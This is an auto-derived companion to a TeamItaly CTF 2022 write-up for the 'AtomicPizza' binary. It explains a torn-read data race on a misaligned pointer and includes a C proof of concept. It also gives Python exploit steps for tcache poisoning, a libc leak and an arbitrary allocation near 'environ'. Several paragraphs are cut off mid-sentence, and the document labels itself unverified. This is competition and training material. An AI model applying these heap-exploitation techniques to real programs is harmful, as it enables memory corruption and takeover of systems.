# TeamItaly CTF 2022

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-EE876164AF1C377E`
> Repository: TeamItaly/TeamItalyCTF-2022
> Original path: AtomicPizza/README.md
> Source: https://github.com/TeamItaly/TeamItalyCTF-2022/blob/56f6d1c2a951132080269782c451692150518d44/AtomicPizza/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: reverse_engineering

**Category:** `reverse_engineering`
**Subcategory:** `decompilation`
**Platform:** TeamItalyCTF 2022
**Difficulty:** 

## Description

The binary is a simple application that lets you create a pizza: you can create / modify / eat (delete) / look at slices. There is an option to select your favorite slice, but it just randomly select a slice and once selected, you can look at it and modify it. The reversing part is a bit tricky if you use the wrong decompiler: because the assert_fail function takes a vararg, some decompilers don't understand what's happening and thinks that that function will never return, thus truncating the functions calling it. I found out that Ghidra and Ida 7.5 works really bad, while Binary ninja and Ida 7.7 works fine, with Ida 7.7 getting an almost source code match. The "normal slice" 's functions looks fine, they handle the slices with exaustive checks and a bit of trolling if you do something wrong (such as asking for a too big topping or answering neither 'y' nor 'n' to a 'y/n' question). The

## Concept

The vulnerability is a data race in the select_favorite_slice and pizza_spinner functions. There are two global variables: the first one is stripped and keeps getting changed in a while loop over the existing slices, while the second one, favorite_slice, is assigned to the first one while the first one is still "spinning". The problem is that the stripped variable is located at 0x...f, so it is not naturally aligned, in particular, the first byte of the pointer is in one QWORD and the other 7 bytes in the successive one. This makes the mov instruction on that address, non atomic and if it happens that the two QWORDs crosses a cache-line, you would have enough time to read a half assigned val

## Objective

Reproduce the documented solution for TeamItaly CTF 2022 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Vulnerability
- Exploit
- Exploit (command 2)
- Exploit (command 3)

## Tools

python, pwntools, ghidra

## Phases

### analysis: Vulnerability

The vulnerability is a data race in the select_favorite_slice and pizza_spinner functions. There are two global variables: the first one is stripped and keeps getting changed in a while loop over the existing slices, while the second one, favorite_slice, is assigned to the first one while the first one is still "spinning". The problem is that the stripped variable is located at 0x...f, so it is not naturally aligned, in particular, the first byte of the pointer is in one QWORD and the other 7 by

```c
#include 
#include 
#include 
#include 
#include 

#pragma pack(1)  // Otherwise the compiler would add one byte of padding after `pad`
struct foo {
    char pad[7];
    __uint64_t val;  // This is at 0x...f
} shared;

void* shuffle(void* args) {
    __uint8_t turn = 0;
    while (1) {
        if (turn) shared.val = 0x4141414141414141ULL;
        else      shared.val = 0x4242424242424242ULL;
        turn ^= 1;
    }
    return NULL;
}

int main () {
    pthread_t th;
    shared.val = 0x4141414141414141ULL;
    size_t attempts = 0;

    pthread_create(&th, NULL, shuffle, NULL);
    while (1) {
        attempts++;
        usleep(1000);
        // With usleep it takes less than 1000 attempts, without it, about 1000000
        // I guess this happens because it leaves some time for the caches to cool down
        __uint64_t extracted = shared.val;
        if (extracted != 0x4141414141414141ULL && extracted != 0x4242424242424242ULL) {
            printf("Taken %ld attempts\n", attempts);
            printf("%#018lx\n", extracted);
            break;
        }
    }

    pthread_cancel(th);
    return 0;
}

// $ gcc -o poc -pthread poc.c
// $ ./poc
// Taken 127 attempts
// 0x4141414141414142
```

### exploitation: Exploit

For each arbitrary allocation we need two chunks: one to overwrite the tcache forward pointer and another one to increment the tcache entry counter otherwise the corrupted pointer would be ignored. So, for the first part we need a total of 7 slices: the first and last will have the right addresses to perform the data race the second and third are for one arbitrary allocation the fourth and fifth for the second one the sixth is a big slice that will go in the unsorted bins and leak the libc The f

```python
fake_slice1 = p16(0x1000) + b"CHECK"
create_slice(1, b"A" * (0x10 - 2) + fake_slice, 0x18 - 3) # 0x20 chunk
create_slice(2, b"AAAA", 0x28 - 3) # 0x30 chunk
create_slice(3, b"AAAA", 0x28 - 3)
create_slice(4, b"AAAA", 0x38 - 3) # 0x40 chunk
create_slice(5, b"AAAA", 0x38 - 3)
create_slice(6, b"AAAA", 0x500 - 3)
create_slice(7, b"AAAA", 0x18 - 3)
```

### exploitation: Exploit (command 2)

For each arbitrary allocation we need two chunks: one to overwrite the tcache forward pointer and another one to increment the tcache entry counter otherwise the corrupted pointer would be ignored. So, for the first part we need a total of 7 slices: the first and last will have the right addresses to perform the data race the second and third are for one arbitrary allocation the fourth and fifth for the second one the sixth is a big slice that will go in the unsorted bins and leak the libc The f

```python
eat_slice(2)
eat_slice(3)
eat_slice(4)
eat_slice(5)
eat_slice(6)
leak = b""
while not leak.startswith(b"CHECK"):
    leak = spin_pizza()
```

### exploitation: Exploit (command 3)

For each arbitrary allocation we need two chunks: one to overwrite the tcache forward pointer and another one to increment the tcache entry counter otherwise the corrupted pointer would be ignored. So, for the first part we need a total of 7 slices: the first and last will have the right addresses to perform the data race the second and third are for one arbitrary allocation the fourth and fifth for the second one the sixth is a big slice that will go in the unsorted bins and leak the libc The f

```python
fake_slice1 = heap_base + 0x2b0
chunk3 = heap_base + 0x2f0
chunk5 = heap_base + 0x360

future_arbitrary_alloc = heap_base + 0x510
target_allocation = libc.symbols["environ"] - 0x30

payload  = b"A" * (chunk3 - fake_slice1 - 0x8 - 2)
payload += p64(0x31)  # Chunk size
payload += p64((chunk3 >> 12) ^ target_allocation)  # Target allocation with safe linking
payload  = payload.ljust(chunk5 - fake_slice1 - 0x8 - 2, b"A")
payload += p64(0x41)
payload += p64((chunk5 >> 12) ^ future_arbitrary_alloc)
edit_favorite_slice(payload, 0x1000 - 1)
```

## Source

- Repository: `TeamItaly/TeamItalyCTF-2022`
- Path: `AtomicPizza/README.md`
- Commit: `56f6d1c2a951132080269782c451692150518d44`
- URL: https://github.com/TeamItaly/TeamItalyCTF-2022/blob/56f6d1c2a951132080269782c451692150518d44/AtomicPizza/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
